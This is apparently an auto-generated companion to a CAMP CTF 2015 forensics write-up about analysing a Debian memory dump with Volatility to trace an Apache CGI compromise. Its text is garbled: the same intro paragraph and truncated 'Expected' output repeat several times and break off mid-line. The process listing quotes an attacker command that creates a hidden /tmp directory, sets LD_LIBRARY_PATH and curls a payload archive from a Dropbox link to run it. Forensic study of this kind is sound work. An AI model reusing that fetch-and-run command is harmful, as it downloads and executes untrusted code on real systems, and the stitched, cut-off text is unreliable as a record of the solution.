# CAMP CTF 2015: APT-incident-response-400

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-37D8352507718384`
> Repository: ctfs/write-ups-2015
> Original path: camp-ctf-2015/forensics/APT-incident-response-400/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/camp-ctf-2015/forensics/APT-incident-response-400/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Camp CTF 2015
**Difficulty:** 

## Description

by polym This writeup is based on following writeups: We are given a (VMWare) memory dump of a yet unkown operating system. The first thing that we do is find out what type of operating system we are dealing with - This is done using either volatility's imageinfo command or searching for operating system unique Strings using strings and grep. Since the former did not work in my case, I tried the latter: Looks like we have a Debian Memory dump! However, for volatility to work, we need a proper profile, since volatility only comes with Windows Profiles (:/). This also means finding or creating a profile with the correct Debian version! We first have to find the correct version using strings, a

## Concept

by polym This writeup is based on following writeups: We are given a (VMWare) memory dump of a yet unkown operating system. The first thing that we do is find out what type of operating system we are dealing with - This is done using either volatility's imageinfo command or searching for operating system unique Strings using strings and grep. Since the former did not work in my case, I tried the latter: Looks like we have a Debian Memory dump! However, for volatility to work, we need a proper profile, since volatility only comes with Windows Profiles (:/). This also means finding or creating a profile with the correct Debian version! We first have to find the correct version using strings, a

## Objective

Reproduce the documented solution for CAMP CTF 2015: APT-incident-response-400 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

curl, gdb, strings, file, volatility, radare2, ltrace

## Phases

### analysis: Write-up

by polym This writeup is based on following writeups: We are given a (VMWare) memory dump of a yet unkown operating system. The first thing that we do is find out what type of operating system we are dealing with - This is done using either volatility's imageinfo command or searching for operating system unique Strings using strings and grep. Since the former did not work in my case, I tried the latter: Looks like we have a Debian Memory dump! However, for volatility to work, we need a proper pr

```bash
strings -a dump.vmem | grep -iEo '(linux|ubuntu|debian|windows)' | sort | uniq -c | sort -n
   1 LInux
   3 WindowS
  17 Ubuntu
  18 DEBIAN
  37 WINDOWS
  38 LINUX
 102 ubuntu
 105 windows
 506 Windows
1573 Linux
3895 Debian
4635 linux
10552 debian
```

**Expected:** $ python2.7 vol.py -f dump.vmem --profile=LinuxDebian608x64 linux_pstree
Name                 Pid             Uid            
init                 1               0              
.udevd               310             0              
..udevd              465             0              
..udevd              468             0              
.portmap             760             1              
.rpc.statd           772             102            
.rsyslogd            901             0              
.rsyslogd            905             0              
.rsyslogd            906             0              
.acpid               926             0              
.apache2             950             0              
..apache2            979             33             
..apache2            980             33             
...get_env.cgi       4299            33             
....bash             4300            33             
.....payload.run     5521            33             
......sh             5522 
...
+$ echo -n /VVOW1jaow== | base64 --decode | xxd -p | tr -d '\n' && echo
fd554e5b58daa3
+$ echo -n qhYMABqJ/4ShTis= | base64 --decode | xxd -p | tr -d '\n' && echo
aa160c001a89ff84a14e2b
+$ echo -

### analysis: Write-up (command 2)

by polym This writeup is based on following writeups: We are given a (VMWare) memory dump of a yet unkown operating system. The first thing that we do is find out what type of operating system we are dealing with - This is done using either volatility's imageinfo command or searching for operating system unique Strings using strings and grep. Since the former did not work in my case, I tried the latter: Looks like we have a Debian Memory dump! However, for volatility to work, we need a proper pr

```bash
strings -a dump.vmem | grep -iEo '(hamm|slink|potato|woody|sarge|etch|lenny|squeeze|wheezy|jessie|stretch)' | sort | uniq -c | sort -n
   1 STRETCH
   1 Slink
   1 Stretch
   2 HAMM
   3 woody
   4 Lenny
   4 potato
   5 sLink
   6 Hamm
   7 SLINK
   8 sarge
   9 Squeeze
  14 stretch
  16 hamm
  17 etCh
  36 lenny
  66 slink
 512 ETCH
 709 etch
9019 squeeze
```

**Expected:** $ python2.7 vol.py -f dump.vmem --profile=LinuxDebian608x64 linux_pstree
Name                 Pid             Uid            
init                 1               0              
.udevd               310             0              
..udevd              465             0              
..udevd              468             0              
.portmap             760             1              
.rpc.statd           772             102            
.rsyslogd            901             0              
.rsyslogd            905             0              
.rsyslogd            906             0              
.acpid               926             0              
.apache2             950             0              
..apache2            979             33             
..apache2            980             33             
...get_env.cgi       4299            33             
....bash             4300            33             
.....payload.run     5521            33             
......sh             5522 
...
+$ echo -n /VVOW1jaow== | base64 --decode | xxd -p | tr -d '\n' && echo
fd554e5b58daa3
+$ echo -n qhYMABqJ/4ShTis= | base64 --decode | xxd -p | tr -d '\n' && echo
aa160c001a89ff84a14e2b
+$ echo -

### analysis: Write-up (command 3)

by polym This writeup is based on following writeups: We are given a (VMWare) memory dump of a yet unkown operating system. The first thing that we do is find out what type of operating system we are dealing with - This is done using either volatility's imageinfo command or searching for operating system unique Strings using strings and grep. Since the former did not work in my case, I tried the latter: Looks like we have a Debian Memory dump! However, for volatility to work, we need a proper pr

```bash
python2.7 vol.py -f dump.vmem --profile=LinuxDebian608x64 linux_psaux
Pid    Uid    Gid    Arguments
1      0      0      init [2]
2      0      0      [kthreadd]
3      0      0      [migration/0]
4      0      0      [ksoftirqd/0]
5      0      0      [watchdog/0]
6      0      0      [events/0]
7      0      0      [cpuset]
8      0      0      [khelper]
9      0      0      [netns]
10     0      0      [async/mgr]
11     0      0      [pm]
12     0      0      [sync_supers]
13     0      0      [bdi-default]
14     0      0      [kintegrityd/0]
15     0      0      [kblockd/0]
16     0      0      [kacpid]
17     0      0      [kacpi_notify]
18     0      0      [kacpi_hotplug]
19     0      0      [kseriod]
21     0      0      [kondemand/0]
22     0      0      [khungtaskd]
23     0      0      [kswapd0]
24     0      0      [ksmd]
25     0      0      [aio/0]
26     0      0      [crypto/0]
194    0      0      [ksuspend_usbd]
195    0      0      [khubd]
196    0      0      [ata/0]
197    0      0      [ata_aux]
198    0      0      [scsi_eh_0]
199    0      0      [scsi_eh_1]
207    0      0      [mpt_poll_0]
208    0      0      [mpt/0]
215    0      0      [scsi_eh_2]
242    0      0      [kjournald]
310    0      0      udevd --daemon
465    0      0      udevd --daemon
468    0      0      udevd --daemon
518    0      0      [kpsmoused]
530    0      0      [kgameportd]
540    0      0      [usbhid_resumer]
760    1      1      /sbin/portmap
772    102    0      /sbin/rpc.statd
901    0      0      /usr/sbin/rsyslogd -c4
926    0      0      /usr/sbin/acpid
950    0      0      /usr/sbin/apache2 -k start
976    0      0      /usr/sbin/atd
979    33     33     /usr/sbin/apache2 -k start
980    33     33     /usr/sbin/apache2 -k start
981    33     33     /usr/sbin/apache2 -k start
982    33     33     /usr/sbin/apache2 -k start
983    33     33     /usr/sbin/apache2 -k start
1035   0      0      /usr/bin/daemon /etc/init.d/mpt-statusd check_mpt
1039   0      0      /bin/sh /etc/init.d/mpt-statusd check_mpt
1040   0      0      /usr/sbin/cron
1181   0      0      sleep 600
1301   101    103    /usr/sbin/exim4 -bd -q30m
1319   0      0      /bin/login --
1320   0      0      /sbin/getty 38400 tty2
1321   0      0      /sbin/getty 38400 tty3
1322   0      0      /sbin/getty 38400 tty4
1323   0      0      /sbin/getty 38400 tty5
1324   0      0      /sbin/getty 38400 tty6
1325   0      0      [flush-8:0]
1335   0      0      dhclient -v -pf /var/run/dhclient.eth0.pid -lf /var/lib/dhcp/dhclient.eth0.leases eth0
1366   0      0      /usr/sbin/sshd
1367   0      0      -bash
1594   33     33     /usr/sbin/apache2 -k start
4178   0      0      watch -n 0.1 ps -aux | grep curl
4299   33     33     /bin/bash /usr/lib/cgi-bin/get_env.cgi
4300   33     33     /bin/bash -c mkdir /tmp/.\ ; LD_LIBRARY_PATH="/tmp/.\ /:$LD_LIBRARY_PATH" ; curl -L -o /tmp/.\ /payload.tar.gz "https://www.dropbox.com/s/4ebxsvbjkopzaxa/payload.tar.gz?dl=1" ; tar xvf /tmp
```

**Expected:** $ python2.7 vol.py -f dump.vmem --profile=LinuxDebian608x64 linux_pstree
Name                 Pid             Uid            
init                 1               0              
.udevd               310             0              
..udevd              465             0              
..udevd              468             0              
.portmap             760             1              
.rpc.statd           772             102            
.rsyslogd            901             0              
.rsyslogd            905             0              
.rsyslogd            906             0              
.acpid               926             0              
.apache2             950             0              
..apache2            979             33             
..apache2            980             33             
...get_env.cgi       4299            33             
....bash             4300            33             
.....payload.run     5521            33             
......sh             5522 
...
+$ echo -n /VVOW1jaow== | base64 --decode | xxd -p | tr -d '\n' && echo
fd554e5b58daa3
+$ echo -n qhYMABqJ/4ShTis= | base64 --decode | xxd -p | tr -d '\n' && echo
aa160c001a89ff84a14e2b
+$ echo -

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `camp-ctf-2015/forensics/APT-incident-response-400/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/camp-ctf-2015/forensics/APT-incident-response-400/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
